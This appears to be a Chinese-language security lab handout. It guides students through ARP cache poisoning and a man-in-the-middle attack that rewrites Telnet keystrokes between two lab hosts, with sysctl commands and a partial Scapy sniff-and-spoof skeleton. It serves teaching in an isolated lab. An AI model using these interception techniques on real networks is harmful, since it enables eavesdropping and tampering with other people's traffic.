A 和 B 通过 Telnet 通信。在这个任务里，M 插到它们之间，修改 A 发给 B 的内容。A 和 B 都有 Telnet 账户 `seed`，密码 `dees`。

### 步骤 1（发动 ARP 缓存投毒攻击）

在 M 上，用任务 1 里的一种攻击给两个缓存投毒：

- 在 A 的缓存里，B 的 IP 地址映射到 M 的 MAC 地址。
- 在 B 的缓存里，A 的 IP 地址映射到 M 的 MAC 地址。

这样，A 和 B 之间的每个数据包都会发到 M。要不停地发送伪造的数据包，比如每 5 秒一次。否则真实的 ARP 消息可能把真正的条目改回来。

### 步骤 2（测试）

先确认 M 上的 IP 转发是关闭的。在 `hostm` 标签页里运行：

```console
# sysctl net.ipv4.ip_forward=0
```

在攻击运行期间，从 A ping B，再从 B ping A。要观察数据包，在 `seed@VM` 标签页里运行 `sudo tcpdump -i seednet -n`。

> **Questions:** ping 收到应答了吗？数据包去了哪里？

### 步骤 3（打开 IP 转发）

打开 M 上的 IP 转发，让 M 像路由器那样在 A 和 B 之间转发数据包。在 `hostm` 标签页里运行：

```console
# sysctl net.ipv4.ip_forward=1
```

然后重复步骤 2。

> **Questions:** 有什么变化？为什么？

### 步骤 4（发动中间人攻击）

现在要在途中修改 Telnet 数据。A 是 Telnet 客户端，B 是服务器。A 连上之后，在 A 的 Telnet 窗口里按下的每个键，都会单独放在一个 TCP 数据包里发给 B。你的程序把每个输入的字符换成一个固定的字符，比如 `Z`。这样，无论用户输入什么，A 的窗口里显示的都是 `Z`。

#### Telnet 的行为

Telnet 通常把你输入的每个字符各自装进一个 TCP 数据包；打字快的话，几个字符可能挤在同一个包里。服务器把每个字符回显回来，客户端这时才显示它。所以你在窗口里看到的字符已经往返了一趟。如果网络断了，你输入的内容要等网络恢复才会出现。如果攻击者在途中把一个字符改成 `Z`，窗口就显示 `Z`，尽管你输入的是别的字符。

#### 攻击

M 已经能收到 A 和 B 之间的 TCP 数据包。M 不再转发它们，而是发送伪造的数据包：

1. 保持 IP 转发打开，从 A 连接 B：在 `hosta` 标签页里运行 `telnet 10.9.0.6`，然后登录。
2. 在 `hostm` 标签页里关闭 IP 转发，再在 A 的 Telnet 窗口里输入一些内容。会发生什么？

   ```console
   # sysctl net.ipv4.ip_forward=0
   ```

3. 在 M 上运行你的嗅探和伪造程序。对于从 A 发往 B 的数据包，它发出一个伪造的数据包，TCP 数据和原来的不同。对于从 B 发往 A 的数据包（Telnet 的响应），它发出一个完全相同的副本。

下面这段骨架代码在 `/home/seed/lab/mitm_sample.py` 里，可以作为起点。它捕获每个 TCP 数据包。对于从 A 发往 B 的数据包，它标出了你要修改的位置：写出这处修改就是本任务。从 B 发往 A 的数据包，它原样发出。

```python
#!/usr/bin/env python3
from scapy.all import *

IP_A = "10.9.0.5"
MAC_A = "02:42:0a:09:00:05"
IP_B = "10.9.0.6"
MAC_B = "02:42:0a:09:00:06"


def spoof_pkt(pkt):
    if pkt[IP].src == IP_A and pkt[IP].dst == IP_B:
         # Create a new packet based on the captured one.
         # 1) We need to delete the checksum in the IP & TCP headers,
         #    because our modification will make them invalid.
         #    Scapy will recalculate them if these fields are missing.
         # 2) We also delete the original TCP payload.

         newpkt = IP(bytes(pkt[IP]))
         del(newpkt.chksum)
         del(newpkt[TCP].payload)
         del(newpkt[TCP].chksum)

         #################################################################
         # Construct the new payload based on the old payload.
         # Students need to implement this part.

         if pkt[TCP].payload:
             data = pkt[TCP].payload.load  # The original payload data
             newdata = data   # No change is made in this sample code

             send(newpkt/newdata)
         else:
             send(newpkt)
         ################################################################

    elif pkt[IP].src == IP_B and pkt[IP].dst == IP_A:
         # Create new packet based on the captured one
         # Do not make any change

         newpkt = IP(bytes(pkt[IP]))
         del(newpkt.chksum)
         del(newpkt[TCP].chksum)
         send(newpkt)


f = 'tcp'
pkt = sniff(iface='eth0', filter=f, prn=spoof_pkt)
```

骨架代码的过滤器 `tcp` 也会捕获程序自己发出的数据包，这会拖慢程序。修改过滤器，让它不捕获自己的数据包。

> **Check:** 检查测试的是步骤 1。两个缓存同时中毒时，检查通过：`hosta` 的缓存把 B 的 IP 地址 `10.9.0.6` 映射到 M 的 MAC 地址；`hostb` 的缓存把 A 的 IP 地址 `10.9.0.5` 映射到 M 的 MAC 地址。两个条目都必须来自 ARP 数据包；你手动添加的条目不能通过。趁你的程序还在发送，运行检查。
